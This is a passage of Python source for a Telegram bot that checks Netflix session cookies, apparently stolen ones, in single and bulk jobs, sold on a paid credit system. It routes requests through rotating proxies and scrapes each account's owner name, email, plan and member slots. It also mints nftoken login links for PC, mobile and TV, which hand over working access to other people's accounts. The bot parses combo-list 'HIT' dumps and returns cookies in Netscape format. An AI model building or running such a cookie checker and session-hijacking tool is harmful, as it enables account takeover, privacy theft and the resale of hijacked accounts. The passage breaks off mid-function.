            slot_keys_remaining = ("availableExtraMemberSlots", "remainingExtraMemberSlots", "extraMembersRemaining", "extraMemberSlotsRemaining", "slotsRemaining", "availableSlots", "remainingSlots", "openExtraMemberSlots", "extraMemberSlotsAvailable", "numAvailableExtraMemberSlots", "extraMemberAvailable", "slotsAvailable", "availableExtraMembers", "addOnSlotsAvailable")
            slot_keys_used = ("usedExtraMemberSlots", "currentExtraMembers", "activeExtraMembers", "extraMemberCount", "numberOfExtraMembers", "numExtraMembers", "extraMembersCount", "purchasedExtraMembers", "activeExtraMemberCount", "filledExtraMemberSlots", "occupiedSlots", "usedSlots", "addOnSlotsUsed")
            slot_keys_max = ("maxExtraMemberCount", "maxExtraMembers", "extraMemberLimit", "extraMemberSlotCount", "extraMemberSlots", "maxExtraMemberSlots", "totalExtraMemberSlots", "extraMemberCapacity", "allowedExtraMembers", "totalSlots", "maxSlots", "slotLimit", "addOnSlotsMax")

            extra_member_slots = _wrapped_num(combined_page, slot_keys_remaining)
            used_slots = _wrapped_num(combined_page, slot_keys_used)
            max_em = _wrapped_num(combined_page, slot_keys_max)

            if extra_member_slots is None:
                extra_member_slots = _scan_any_int(combined_page, r"(?:available|remaining|open)\s*extra\s*member\s*slots?")
            if used_slots is None:
                used_slots = _scan_any_int(combined_page, r"(?:used|current|active|filled)\s*extra\s*member(?:s|\s*slots?)?")
            if max_em is None:
                max_em = _scan_any_int(combined_page, r"(?:max|total|allowed)\s*extra\s*member(?:s|\s*slots?)?")

            if extra_member_slots is None:
                for pat in (r"(\d+)\s+extra\s+member\s+slots?\s+(?:available|remaining|left)", r"(?:available|remaining|left)[:\s]+(\d+)\s+extra\s+member"):
                    m = re.search(pat, combined_page, flags=re.I)
                    if m:
                        extra_member_slots = m.group(1)
                        break

            used_flags = len(re.findall(r'"(?:isExtraMember|extraMember|isAddOnProfile)"\s*:\s*true', combined_page, flags=re.I))
            used_flags += len(re.findall(r'"profileType"\s*:\s*"EXTRA_MEMBER"', combined_page, flags=re.I))
            used_flags += len(re.findall(r'"__typename"\s*:\s*"ExtraMember"', combined_page, flags=re.I))
            if used_slots is None and used_flags > 0:
                used_slots = str(used_flags)

            addon_states = []
            m_addon = re.search(r'"addOnSlots"\s*:\s*\{\s*"fieldType"\s*:\s*"Custom"\s*,\s*"value"\s*:\s*\[', combined_page)
            if m_addon:
                start = m_addon.end() - 1
                depth = 0
                end = None
                for j, ch in enumerate(combined_page[start:], start):
                    if ch == "[":
                        depth += 1
                    elif ch == "]":
                        depth -= 1
                        if depth == 0:
                            end = j + 1
                            break
                if end:
                    arr = combined_page[start:end]
                    addon_states = re.findall(r'"slotState"\s*:\s*\{[^{}]{0,160}"value"\s*:\s*"([^"]+)"', arr)
            if not addon_states:
                addon_states = re.findall(r'"fieldGroup"\s*:\s*"AddOnSlot"[\s\S]{0,400}?"slotState"\s*:\s*\{[^{}]*"value"\s*:\s*"([^"]+)"', combined_page)

            addon_occupied = addon_available = addon_unpurchased = 0
            addon_total_seen = 0
            if addon_states:
                for st in addon_states:
                    su = (st or "").upper()
                    if "OCCUPIED" in su or su in ("ACTIVE", "IN_USE", "FILLED"):
                        addon_occupied += 1
                        addon_total_seen += 1
                    elif "AVAILABLE" in su or "EMPTY" in su or "UNOCCUPIED" in su or "OPEN" in su:
                        addon_available += 1
                        addon_total_seen += 1
                    elif "UNPURCHASED" in su or "NOT_PURCHASED" in su:
                        addon_unpurchased += 1
                        addon_total_seen += 1

            if extra_member_slots is None:
                m = re.search(r'(\d+)\s+more\s+slots?\s+available', combined_page, flags=re.I)
                if m:
                    extra_member_slots = m.group(1)

            feature_hit = bool(re.search(r'"type"\s*:\s*"EXTRA_MEMBER"', combined_page)) or bool(re.search(r'"availableFeatures"[^]]*EXTRA_MEMBER', combined_page, flags=re.I))
            show_em = _wrapped_bool(combined_page, ("showExtraMemberSection", "canAddExtraMember", "canInviteExtraMember", "hasExtraMemberSlots", "extraMemberSupported", "supportsExtraMember", "isExtraMemberEligible", "extraMemberEligible"))
            if show_em is None and em_page:
                if re.search(r"Buy an extra member|extra member slot|addextramember", em_page, re.I):
                    if not re.search(r"not eligible|cannot add|not available", em_page, re.I):
                        show_em = True

            slots_source = None
            if addon_total_seen > 0 and extra_member_slots is None:
                extra_member_slots = str(addon_available + addon_unpurchased)
                slots_source = "addOnSlots"
                if used_slots is None and addon_occupied:
                    used_slots = str(addon_occupied)
                if max_em is None:
                    max_em = str(addon_occupied + addon_available + addon_unpurchased)
            elif extra_member_slots is not None:
                slots_source = "page_key"
            if extra_member_slots is None and used_slots is not None and max_em is not None:
                try:
                    extra_member_slots = str(max(0, int(max_em) - int(used_slots)))
                    slots_source = "max-minus-used"
                except Exception:
                    extra_member_slots = None
            if extra_member_slots is None:
                if show_em is False and not feature_hit and (used_slots is None or str(used_slots) in ("0", "")):
                    extra_member_slots = "0"
                    slots_source = "page_explicit_none"
                else:
                    extra_member_slots = "Unknown"
                    slots_source = "unknown"

            extra_members = False
            try:
                if used_slots is not None and int(used_slots) > 0: extra_members = True
            except Exception: pass
            if not extra_members and feature_hit: extra_members = True
            if not extra_members and show_em is True: extra_members = True
            try:
                if not extra_members and max_em is not None and int(max_em) > 0: extra_members = True
                if not extra_members and extra_member_slots not in (None, "Unknown") and str(extra_member_slots).isdigit() and int(extra_member_slots) > 0: extra_members = True
            except Exception: pass

            if membership == "CURRENT_MEMBER":
                if playback_allowed is None and on_hold is not True: playback_allowed = True
                if paused is None and on_hold is not True: paused = False
                if pending_pause is None: pending_pause = False
                if free_trial is None: free_trial = False
                if household_active is None: household_active = True if on_hold is not True else False
                if account_owner is None: account_owner = True
                if ads_plan is None: ads_plan = False
            if on_hold is None: on_hold = False
            if profiles == "?" and membership == "CURRENT_MEMBER": profiles = "1"

            pc_link = mobile_link = minted_token = tv_link = mint_error = None
            try:
                mint_proxies = dict(session.proxies) if session.proxies else None
                minted = mint_nftoken(cookies, proxies=mint_proxies)
                minted_token = minted
                pc_link = "https://netflix.com/?nftoken=" + minted
                mobile_link = "https://netflix.com/unsupported?nftoken=" + minted
                tv_link = "https://netflix.com/tv2?nftoken=" + minted
                ok_login, verify_info = verify_nftoken_login(minted, proxies=mint_proxies)
                if not ok_login:
                    mint_error = "token minted; browser verify soft-fail ({})".format(verify_info)
            except Exception as exc:
                mint_error = _sanitize_error(exc, 200)

            return {
                "status": "working", "membership": membership, "plan": plan, "video_quality": video_quality,
                "max_streams": max_streams, "name": name, "email": email, "country": country, "member_since": member_since,
                "extra_members": extra_members, "profiles": profiles, "household_active": household_active,
                "playback_allowed": playback_allowed, "has_service": has_service, "paused": paused, "pending_pause": pending_pause,
                "on_hold": on_hold, "account_owner": account_owner, "extra_member_slots": extra_member_slots,
                "extra_member_slots_source": slots_source, "ads_plan": ads_plan, "free_trial": free_trial,
                "partner_billed": partner_billed, "password_status": password_status, "credits_remaining": credits_remaining,
                "token": minted_token, "pc_link": pc_link, "mobile_link": mobile_link, "tv_link": tv_link,
                "mint_error": mint_error, "cookies": cookies, "message": "OK",
            }

        except (RequestException, ConnectionError, RemoteDisconnected):
            next_proxy = get_next_proxy()
            if next_proxy:
                session.proxies.update({"http": next_proxy, "https": next_proxy})
            time.sleep(1)
            continue

    return {"status": "error", "message": "Failed after {} retries".format(MAX_RETRIES)}


def format_bulk_block(result, source="batch"):
    def yn(v):
        if v is True: return "Yes"
        if v is False: return "No"
        if v is None: return "?"
        return str(v)

    ts = datetime.now(timezone.utc).isoformat()
    token = result.get("token") or ""
    pc = result.get("pc_link") or (("https://netflix.com/?nftoken=" + token) if token else "")
    mobile = result.get("mobile_link") or (("https://netflix.com/unsupported?nftoken=" + token) if token else "")
    ios = result.get("tv_link") or (("https://netflix.com/tv2?nftoken=" + token) if token else "")
    status = "SUCCESS" if result.get("status") == "working" else str(result.get("status") or "FAIL").upper()

    lines = [
        "══════════════════════════════════════════════════",
        "🍿 Netflix Cookie Check Report",
        "═══════════════════════════════════",
        "✅ Status      : " + status,
        "📥 Source      : " + source,
        "📅 Timestamp   : " + ts,
        "🤖 Checked by  : @netflix_checker_token_bot",
    ]
    if token:
        lines.append("🔗 PC Login    : " + pc)
        lines.append("🔗 Mobile Login: " + mobile)
        lines.append("🔗 TV Login   : " + ios)
    else:
        lines.append("❌ Login links : " + _sanitize_error(result.get("mint_error") or "none", 200))
    lines.append("📊 Account Details")
    lines.append("──────────────────────")
    lines.append("⚡ Status")
    lines.append("  📋 Membership: " + str(result.get("membership") or "UNKNOWN"))
    lines.append("  🏠 Household Active: " + yn(result.get("household_active")))
    lines.append("  ▶️ Playback Allowed: " + yn(result.get("playback_allowed")))
    lines.append("  🟢 Has Service: " + yn(result.get("has_service")))
    lines.append("  ⏸️ Paused: " + yn(result.get("paused")))
    lines.append("  ⏳ Pending Pause: " + yn(result.get("pending_pause")))
    lines.append("  🛑 On Hold: " + yn(result.get("on_hold")))
    lines.append("  📺 Plan: " + str(result.get("plan") or "Unknown"))
    lines.append("  🖥️ Video Quality: " + str(result.get("video_quality") or "Unknown"))
    lines.append("  📡 Max Streams: " + str(result.get("max_streams") if result.get("max_streams") is not None else "?"))
    lines.append("👤 Profile / Plan")
    lines.append("👤 Name: " + str(result.get("name") or "?"))
    lines.append("  📧 Email: " + str(result.get("email") or "?"))
    lines.append("  🌍 Country: " + str(result.get("country") or "?"))
    lines.append("  🗓️ Member Since: " + str(result.get("member_since") or "?"))
    lines.append("  👑 Account Owner: " + yn(result.get("account_owner")))
    lines.append("  👥 Extra Members: " + yn(result.get("extra_members")))

    _slots = result.get("extra_member_slots")
    _slots_src = result.get("extra_member_slots_source")
    _slots_disp = str(_slots) if _slots is not None else "?"
    if _slots_src == "unknown" or _slots in (None, "Unknown"):
        _slots_disp = "Unknown"
    lines.append("  ➕ Extra Member Slots: " + _slots_disp)

    lines.append("  🎭 Profiles: " + str(result.get("profiles") if result.get("profiles") is not None else "?"))
    lines.append("  📣 Ads Plan: " + yn(result.get("ads_plan")))
    lines.append("  🎁 Free Trial: " + yn(result.get("free_trial")))
    lines.append("  🤝 Partner Billed: " + yn(result.get("partner_billed")))
    lines.append("  🔑 Password Status: " + str(result.get("password_status") or "?"))
    lines.append("🍪 Cookie (Netscape Format)")
    lines.append("───────────────────────────────────")
    lines.append(cookies_to_netscape(result.get("cookies") or []).rstrip())
    lines.append("")
    return "\n".join(lines)


def split_cookie_bundles(raw):
    if isinstance(raw, (bytes, bytearray)):
        raw = raw.decode("utf-8", errors="ignore")
    text = str(raw).replace("\r\n", "\n").replace("\r", "\n")

    hit_pattern = re.compile(r"(?:^|[•\-\*\s])Cookie\s*:\s*NetflixId=([^\s;\n\r]+)", flags=re.IGNORECASE | re.MULTILINE)
    hit_vals = hit_pattern.findall(text)
    if not hit_vals:
        if re.search(r"(?i)HIT\s*#|Token Results|Phone Login|PC Login", text):
            hit_vals = re.findall(r"(?:^|[;\s\n•\-\*])NetflixId=([^\s;\n\r]+)", text, flags=re.IGNORECASE)
    if hit_vals:
        bundles, seen = [], set()
        for val in hit_vals:
            val = val.strip().strip('"').strip("'").rstrip(".,)|")
            if not val or val in seen: continue
            seen.add(val)
            bundles.append([_cookie_obj("NetflixId", val)])
        if bundles: return bundles

    parts = re.split(r'(?m)(?=^# Netscape HTTP Cookie File)', text)
    parts = [p.strip() for p in parts if p.strip()]
    if len(parts) > 1:
        bundles = []
        for part in parts:
            c = load_cookies(part)
            if c: bundles.append(c)
        if bundles: return bundles

    lines = text.split("\n")
    current, bundles, found_any = [], [], False
    for line in lines:
        stripped = line.strip()
        is_nf = False
        if "\t" in line or re.search(r"\sNetflixId\s", " " + line):
            fields = line.split("\t") if "\t" in line else line.split()
            if len(fields) >= 7 and fields[5] == "NetflixId":
                is_nf = True
            elif len(fields) >= 6 and fields[-2] == "NetflixId":
                is_nf = True
        if re.match(r"^(?:Cookie\s*:\s*)?NetflixId=", stripped, flags=re.IGNORECASE):
            is_nf = True
        if is_nf and current:
            c = load_cookies("\n".join(current))
            if c:
                bundles.append(c)
                found_any = True
            current = [line]
        else:
            current.append(line)
    if current:
        c = load_cookies("\n".join(current))
        if c:
            bundles.append(c)
            found_any = True
    if found_any and len(bundles) > 1:
        return bundles

    c = load_cookies(text)
    return [c] if c else []


def reply_result(status_msg, result, update, context):
    try:
        st = (result or {}).get("status")
        bump_user_stats(update.effective_user.id, status=st)
        touch_user(update, action="check_" + str(st or "unknown"))
    except Exception:
        pass

    def _safe_show(text):
        try:
            tg_edit(status_msg, text)
            return
        except FloodBan as exc:
            _safe_print("[!] reply_result: {}".format(exc))
            return
        except Exception as exc:
            _safe_print("[!] reply_result edit failed: {}".format(exc))
        try:
            tg_reply(update, text)
        except FloodBan as exc2:
            _safe_print("[!] reply_result: {}".format(exc2))
        except Exception as exc2:
            _safe_print("[!] reply_result send failed: {}".format(exc2))

    if result["status"] == "working":
        _safe_show(ui.single_check_result(result))
        return
    if result["status"] == "expired":
        msg = ui.warning_card("Cookie Expired", [
            "Reason · " + ui.code(_sanitize_error(result.get("message") or "redirected / login required", 160)),
            "", ui.italic("This cookie no longer grants access."),
        ])
        _safe_show(msg)
        return
    msg = ui.error_card("Check Failed", [
        "Detail · " + ui.code(_sanitize_error(result.get("message") or "unknown error", 160)),
        "", ui.italic("Retry with a fresh cookie export."),
    ])
    _safe_show(msg)


def _mongo_db():
    global _MONGO_CLIENT
    if not MONGO_URI:
        raise RuntimeError("MONGO_URI env var missing")
    if _MONGO_CLIENT is None:
        kwargs = {"serverSelectionTimeoutMS": 12000, "connectTimeoutMS": 12000, "socketTimeoutMS": 20000, "tls": True, "tlsAllowInvalidCertificates": True, "retryWrites": True}
        try:
            _MONGO_CLIENT = MongoClient(MONGO_URI, **kwargs)
            _MONGO_CLIENT.admin.command("ping")
        except TypeError:
            kwargs.pop("tlsAllowInvalidCertificates", None)
            kwargs.pop("tls", None)
            kwargs["ssl"] = True
            kwargs["ssl_cert_reqs"] = 0
            _MONGO_CLIENT = MongoClient(MONGO_URI, **kwargs)
            _MONGO_CLIENT.admin.command("ping")
    return _MONGO_CLIENT[MONGO_DB]

def _credits_col():
    global _CREDITS_COL
    if _CREDITS_COL is not None: return _CREDITS_COL
    col = _mongo_db()["credits"]
    col.create_index("user_id", unique=True)
    _CREDITS_COL = col
    return col

def _users_col():
    global _USERS_COL
    if _USERS_COL is not None: return _USERS_COL
    col = _mongo_db()["users"]
    col.create_index("user_id", unique=True)
    _USERS_COL = col
    return col

def _activity_col():
    global _ACTIVITY_COL
    if _ACTIVITY_COL is not None: return _ACTIVITY_COL
    col = _mongo_db()["activity"]
    col.create_index([("user_id", 1), ("ts", -1)])
    col.create_index("ts")
    _ACTIVITY_COL = col
    return col

def _now_iso():
    return datetime.now(timezone.utc).isoformat()

def touch_user(update, action=None, extra=None):
    try:
        u = update.effective_user
        if u is None: return
        uid = int(u.id)
        chat = update.effective_chat
        now = _now_iso()
        profile = {
            "user_id": uid, "username": u.username or "", "first_name": u.first_name or "", "last_name": u.last_name or "",
            "language_code": getattr(u, "language_code", None) or "", "is_bot": bool(getattr(u, "is_bot", False)),
            "is_admin": is_admin(uid), "chat_id": int(chat.id) if chat is not None else uid, "last_seen": now, "last_action": action or "touch",
        }
        if extra and isinstance(extra, dict): profile.update(extra)
        _users_col().update_one({"user_id": uid}, {
            "$set": profile,
            "$setOnInsert": {"created_at": now, "checks_total": 0, "checks_ok": 0, "checks_expired": 0, "checks_error": 0, "credits_spent": 0},
        }, upsert=True)
        if action:
            row = {"user_id": uid, "username": u.username or "", "action": action, "ts": now}
            if extra and isinstance(extra, dict): row["extra"] = extra
            _activity_col().insert_one(row)
    except Exception:
        pass

def bump_user_stats(user_id, status=None, spent=0):
    try:
        uid = int(user_id)
        inc = {}
        if spent: inc["credits_spent"] = int(spent)
        if status == "working": inc["checks_total"] = 1; inc["checks_ok"] = 1
        elif status == "expired": inc["checks_total"] = 1; inc["checks_expired"] = 1
        elif status in ("error", "duplicate"): inc["checks_total"] = 1; inc["checks_error"] = 1
        elif status is None and spent: pass
        else:
            if status: inc["checks_total"] = 1
        if not inc: return
        _users_col().update_one({"user_id": uid}, {"$inc": inc, "$set": {"last_seen": _now_iso()}}, upsert=True)
    except Exception:
        pass

def get_credits(user_id):
    try:
        doc = _credits_col().find_one({"user_id": int(user_id)})
        if not doc: return 0
        return int(doc.get("balance") or 0)
    except Exception:
        return 0

def add_credits(user_id, amount):
    amount = int(amount)
    col = _credits_col()
    doc = col.find_one_and_update(
        {"user_id": int(user_id)},
        {"$inc": {"balance": amount}, "$set": {"updated_at": _now_iso()}, "$setOnInsert": {"user_id": int(user_id), "created_at": _now_iso()}},
        upsert=True, return_document=ReturnDocument.AFTER,
    )
    bal = int((doc or {}).get("balance") or 0)
    if bal < 0:
        col.update_one({"user_id": int(user_id)}, {"$set": {"balance": 0, "updated_at": _now_iso()}})
        return 0
    return bal

def set_credits(user_id, amount):
    amount = max(0, int(amount))
    _credits_col().update_one(
        {"user_id": int(user_id)},
        {"$set": {"user_id": int(user_id), "balance": amount, "updated_at": _now_iso()}, "$setOnInsert": {"created_at": _now_iso()}},
        upsert=True,
    )
    return amount

def take_credit(user_id):
    if is_admin(user_id): return True, get_credits(user_id)
    try:
        doc = _credits_col().find_one_and_update(
            {"user_id": int(user_id), "balance": {"$gte": 1}},
            {"$inc": {"balance": -1}, "$set": {"updated_at": _now_iso()}},
            return_document=ReturnDocument.AFTER,
        )
    except Exception:
        return False, 0
    if not doc: return False, get_credits(user_id)
    try:
        bump_user_stats(user_id, spent=1)
    except Exception:
        pass
    return True, int(doc.get("balance") or 0)

def is_admin(user_id):
    try:
        return int(user_id) in ADMIN_IDS
    except Exception:
        return False


_KEYBOARD_CACHE = {}
def main_keyboard(user_id=None):
    admin = (user_id is not None and is_admin(user_id))
    if admin in _KEYBOARD_CACHE: return _KEYBOARD_CACHE[admin]
    rows = [
        [{"text": "🏠 Start"}],
        [{"text": "✅ Single Check"}, {"text": "📦 Bulk Check"}],
        [{"text": "❌ Cancel Bulk"}, {"text": "💳 My Credits"}],
        [{"text": "📊 Status"}, {"text": "ℹ️ Help"}],
    ]
    if admin:
        rows.append([{"text": "🎁 Grant"}, {"text": "⚙️ Set Credits"}, {"text": "👤 User Credits"}])
        rows.append([{"text": "📡 Live Bulks"}])
    kb = {"keyboard": rows, "resize_keyboard": True, "one_time_keyboard": False}
    _KEYBOARD_CACHE[admin] = kb
    return kb

def get_mode(user_id):
    return USER_MODE.get(user_id)


def start(update, context):
    uid = update.effective_user.id
    touch_user(update, action="start")
    USER_MODE[uid] = None
    bal = get_credits(uid)
    bal_s = "unlimited" if is_admin(uid) else str(bal)
    
    tg_reply(
        update,
        ui.start_menu(bal_s, is_admin(uid)),
        reply_markup=main_keyboard(uid),
    )

def cmd_chk(update, context):
    uid = update.effective_user.id
    touch_user(update, action="mode_chk")
    USER_MODE[uid] = "chk"
    bal = get_credits(uid)
    bal_s = "unlimited" if is_admin(uid) else str(bal)
    
    tg_reply(
        update,
        ui.mode_armed("Single Check", bal_s),
        reply_markup=main_keyboard(uid),
    )

def cmd_bulk(update, context):
    uid = update.effective_user.id
    touch_user(update, action="mode_bulk")
    USER_MODE[uid] = "bulk"
    bal = get_credits(uid)
    bal_s = "unlimited" if is_admin(uid) else str(bal)
    
    tg_reply(
        update,
        ui.mode_armed("Bulk Check", bal_s),
        reply_markup=main_keyboard(uid),
    )

def status(update, context):
    uid = update.effective_user.id
    bal = get_credits(uid)
    bal_s = "unlimited" if is_admin(uid) else str(bal)
    with BULK_LOCK:
        running = len(BULK_JOBS)
        qlen = len(BULK_QUEUE)
        
    tg_reply(
        update,
        ui.system_status(get_mode(uid), bal_s, len(VALID_PROXIES), running, MAX_PARALLEL_BULKS, qlen),
        reply_markup=main_keyboard(uid),
    )

def cmd_credits(update, context):
    uid = update.effective_user.id
    args = context.args if context.args else []
    
    if args and is_admin(uid):
        try:
            target = int(args[0])
        except Exception:
            tg_reply(update, ui.usage_credits())
            return
        tg_reply(update, ui.user_credits(str(get_credits(target))))
        return
        
    bal = get_credits(uid)
    bal_s = "unlimited" if is_admin(uid) else str(bal)
    tg_reply(update, ui.user_credits(bal_s), reply_markup=main_keyboard(uid))

def cmd_grant(update, context):
    if not is_admin(update.effective_user.id):
        tg_reply(update, ui.admin_only())
        return
    args = context.args if context.args else []
    if len(args) < 2:
        tg_reply(update, ui.card("Grant Credits", [ui.code("/grant <user_id> <amount>"), ui.code("/setcredits <user_id> <amount>")]))
        return
    try:
        target = int(args[0])
        amount = int(args[1])
    except Exception:
        tg_reply(update, ui.invalid_input("user_id and amount must be integers."))
        return
        
    touch_user(update, action="grant", extra={"target": target, "amount": amount})
    new_bal = add_credits(target, amount)
    
    tg_reply(update, ui.admin_grant_success(target, amount, new_bal))
    try:
        tg_send(context.bot, target, ui.credits_received(amount, new_bal))
    except Exception:
        pass

def cmd_setcredits(update, context):
    if not is_admin(update.effective_user.id):
        tg_reply(update, ui.admin_only())
        return
    args = context.args if context.args else []
    if len(args) < 2:
        tg_reply(update, ui.card("Set Credits", [ui.code("/setcredits <user_id> <amount>")]))
        return
    try:
        target = int(args[0])
        amount = int(args[1])
    except Exception:
        tg_reply(update, ui.invalid_input("user_id and amount must be integers."))
        return
        
    touch_user(update, action="setcredits", extra={"target": target, "amount": amount})
    new_bal = set_credits(target, amount)
    
    tg_reply(update, ui.success_card("Credits Set", [
        f"User: {ui.code(str(target))}",
        f"Balance: {ui.code(str(new_bal))}"
    ]))

def run_single(update, context, data):
    uid = update.effective_user.id
    ok, bal = take_credit(uid)
    if not ok:
        tg_reply(update, ui.not_enough_credits(1, bal), reply_markup=main_keyboard(uid))
        return
        
    bal_s = "∞" if is_admin(uid) else str(bal)
    status_msg = tg_reply(update, ui.single_check_loading(bal_s, 0))

    def edit_func(new_text):
        tg_edit(status_msg, new_text)

    stop_anim = ui.animated_loading_bar(
        edit_func,
        lambda pct: ui.single_check_loading(bal_s, pct),
        duration_steps=8
    )

    cookies = data if isinstance(data, list) else load_cookies(data)
    if not cookies:
        if not is_admin(uid): add_credits(uid, 1)
        stop_anim.set()
        try: tg_edit(status_msg, ui.single_parse_failed())
        except Exception: pass
        return
        
    result = check_single_cookie(cookies)
    
    stop_anim.set()
    reply_result(status_msg, result, update, context)

def _next_job_id():
    global BULK_JOB_SEQ
    with BULK_LOCK:
        BULK_JOB_SEQ += 1
        return "B{}".format(BULK_JOB_SEQ)

def _notify_queue_positions():
    with BULK_LOCK:
        snapshot = list(BULK_QUEUE)
    for i, item in enumerate(snapshot, 1):
        if not isinstance(item, (list, tuple)) or len(item) < 5: continue
        qbot, qchat, qmid = item[0], item[1], item[4]
        if not qmid: continue
        try:
            if _flood_ban_active(): continue
            kb = InlineKeyboardMarkup([[
                InlineKeyboardButton("❌ Cancel this job", callback_data="canceljob:{}".format(item[6]))
            ]])
            qbot.edit_message_text(
                chat_id=qchat, message_id=qmid,
                text=ui.bulk_queued(i, "?", "waiting"),
                parse_mode="HTML", disable_web_page_preview=True, reply_markup=kb
            )
        except Exception:
            pass

def _progress_text(done, total, valid, expired, errors, skipped, seconds, cancelled=False, thread_error=None, final=False, job_id=None, source=None):
    return ui.bulk_progress(job_id, source, done, total, valid, expired, errors, seconds, cancelled, final, thread_error)

def _send_bulk_report(bot, chat_id, blocks, working, expired, errors, skipped, taken, cancelled, last_done, total, source="batch", job_id=None):
    if not blocks:
        if cancelled:
            try:
                tg_send(bot, chat_id, ui.job_cancelled_no_working(job_id, last_done, total, expired, errors, taken))
            except Exception: pass
        return
    pct = int(100.0 * last_done / max(total, 1))
    header = "Netflix Bulk Report{}\nChecked by @netflix_checker_token_bot\nWorking: {} | Expired: {} | Error: {} | Skipped: {}\nProgress: {}/{} ({}%){}\nTime Taken: {:.2f}s\nSource: {}\nGenerated: {}\n\n".format(
        " (PARTIAL — cancelled)" if cancelled else "", working, expired, errors, skipped, last_done, total, pct, " — stopped early" if cancelled else "", taken, source or "batch", datetime.now(timezone.utc).isoformat()
    )
    body = header + "\n".join(blocks)
    body = body.encode("utf-8", errors="surrogatepass").decode("utf-8", errors="replace")
    bio = io.BytesIO(body.encode("utf-8", errors="replace"))
    if cancelled:
        bio.name = "netflix_bulk_partial_{}pct.txt".format(pct)
        caption = "Partial report · {}% · working: {} · cancelled · {:.2f}s".format(pct, working, taken)
    else:
        bio.name = "netflix_bulk_report.txt"
        caption = "Bulk done · working only: {} · {:.2f}s".format(working, taken)
    try:
        try: bio.seek(0)
        except Exception: pass
        tg_send_document(bot, chat_id, bio, caption=caption)
    except Exception as exc:
        print("[!] bulk file send: {}".format(exc))
        try: tg_send(bot, chat_id, ui.error_card("Report send failed", [ui.code(_sanitize_error(exc, 200))]))
        except Exception: pass

def run_bulk_job(bot, chat_id, bundles, user_id, source="batch", job_id=None, start_msg_id=None):
    if not job_id: job_id = _next_job_id()
    total = len(bundles)
    working = expired = errors = skipped = 0
    blocks = []
    progress_id = None
    cancelled = False
    thread_error = None
    t0 = time.time()
    source = (source or "batch")[:80]

    with BULK_LOCK:
        BULK_JOBS[job_id] = {"job_id": job_id, "user_id": user_id, "chat_id": chat_id, "bot": bot, "total": total, "done": 0, "working": 0, "expired": 0, "errors": 0, "skipped": 0, "start": t0, "cancel": False, "source": source}

    def elapsed(): return time.time() - t0

    def user_cancelled():
        with BULK_LOCK:
            if user_id in BULK_CANCEL_USERS: return True
            job = BULK_JOBS.get(job_id) or {}
            return bool(job.get("cancel"))

    try:
        msg = tg_send(bot, chat_id, _progress_text(0, total, 0, 0, 0, 0, 0.0, job_id=job_id, source=source))
        progress_id = msg.message_id if msg else None
    except Exception as exc:
        progress_id = None
        print("[!] bulk progress send failed: {}".format(exc))

    last_progress_edit = [0.0]

    def edit_progress(done, final=False):
        if not progress_id: return
        now = time.monotonic()
        if not final and (now - last_progress_edit[0]) < 4.0: return
        last_progress_edit[0] = now
        text = _progress_text(done, total, working, expired, errors, skipped, elapsed(), cancelled=cancelled, thread_error=thread_error, final=final, job_id=job_id, source=source)
        if _flood_ban_active(): return
        for attempt in range(2):
            try:
                bot.edit_message_text(
                    chat_id=chat_id, message_id=progress_id, text=text,
                    parse_mode=PARSE_HTML, disable_web_page_preview=True
                )
                return
            except RetryAfter as exc:
                try: _sleep_retry_after(exc, "bulk_progress")
                except FloodBan as fb:
                    _safe_print("[!] bulk progress: {}".format(fb)); return
            except FloodBan as fb:
                _safe_print("[!] bulk progress: {}".format(fb)); return
            except Exception as exc:
                _safe_print("[!] bulk progress edit: {}".format(exc)); return

    last_done = 0
    try:
        for idx, cookies in enumerate(bundles, 1):
            if user_cancelled():
                cancelled = True
                break
            try:
                ok, bal = take_credit(user_id)
            except Exception as exc:
                errors += 1; thread_error = "credit: {}".format(exc); break
            if not ok:
                skipped += total - idx + 1
                try: tg_send(bot, chat_id, ui.out_of_credits(job_id, idx, total))
                except Exception: pass
                break
            try:
                result = check_single_cookie(cookies)
                if not result.get("cookies"): result["cookies"] = cookies
                st = result.get("status")
                if st == "working":
                    working += 1; blocks.append(format_bulk_block(result, source=source))
                elif st == "expired":
                    expired += 1
                else:
                    errors += 1
            except Exception as exc:
                errors += 1; thread_error = str(exc); print("[!] bulk cookie error: {}".format(exc))
                try:
                    if not is_admin(user_id): add_credits(user_id, 1)
                except Exception: pass
            last_done = idx
            with BULK_LOCK:
                job = BULK_JOBS.get(job_id)
                if job is not None:
                    job.update({"done": last_done, "working": working, "expired": expired, "errors": errors, "skipped": skipped})
            edit_progress(idx)
    except Exception as exc:
        thread_error = str(exc); errors += 1; print("[!] bulk thread error: {}".format(exc))

    taken = elapsed()
    edit_progress(last_done if cancelled else max(last_done, working + expired + errors), final=True)

    if start_msg_id:
        try:
            if cancelled:
                bot.edit_message_text(
                    chat_id=chat_id, message_id=start_msg_id,
                    text=ui.warning_card("Job Cancelled", [f"Job: {ui.code(str(job_id))}", f"File: {ui.code(str(source)[:40])}", "Partial report is being generated."]),
                    parse_mode=PARSE_HTML, disable_web_page_preview=True, reply_markup=None
                )
            else:
                bot.edit_message_reply_markup(chat_id=chat_id, message_id=start_msg_id, reply_markup=None)
        except Exception: pass

    if cancelled:
        try:
            tg_send(bot, chat_id, ui.bulk_cancel_summary(job_id, last_done, total, working, expired, errors, taken))
        except Exception: pass

    _send_bulk_report(bot, chat_id, blocks, working, expired, errors, skipped, taken, cancelled, last_done, total, source=source, job_id=job_id)

    if not blocks and not cancelled:
        try: tg_send(bot, chat_id, ui.bulk_empty(job_id, taken))
        except Exception: pass

    next_job = None
    try:
        with BULK_LOCK:
            BULK_JOBS.pop(job_id, None)
            still = any(j.get("user_id") == user_id for j in BULK_JOBS.values())
            if not still: BULK_CANCEL_USERS.discard(user_id)
            if BULK_QUEUE and len(BULK_JOBS) < MAX_PARALLEL_BULKS: next_job = BULK_QUEUE.pop(0)
    except Exception as exc:
        print("[!] bulk cleanup failed: {}".format(exc)); next_job = None

    try: _notify_queue_positions()
    except Exception as exc: print("[!] queue notify failed: {}".format(exc))

    if next_job:
        nbot, nchat, nbundles, nuid = next_job[0], next_job[1], next_job[2], next_job[3]
        nmid = next_job[4] if len(next_job) >= 5 else None
        nsource = next_job[5] if len(next_job) >= 6 else "batch"
        njob = _next_job_id()
        
        started_note = ui.queue_started_notification(njob, len(nbundles), nsource)
        n_kb = InlineKeyboardMarkup([[InlineKeyboardButton("❌ Cancel this job", callback_data="canceljob:{}".format(njob))]])
        
        if nmid:
            try: nbot.edit_message_text(chat_id=nchat, message_id=nmid, text=started_note, parse_mode=PARSE_HTML, disable_web_page_preview=True, reply_markup=n_kb)
            except Exception:
                try: 
                    msg = tg_send(nbot, nchat, started_note, reply_markup=n_kb)
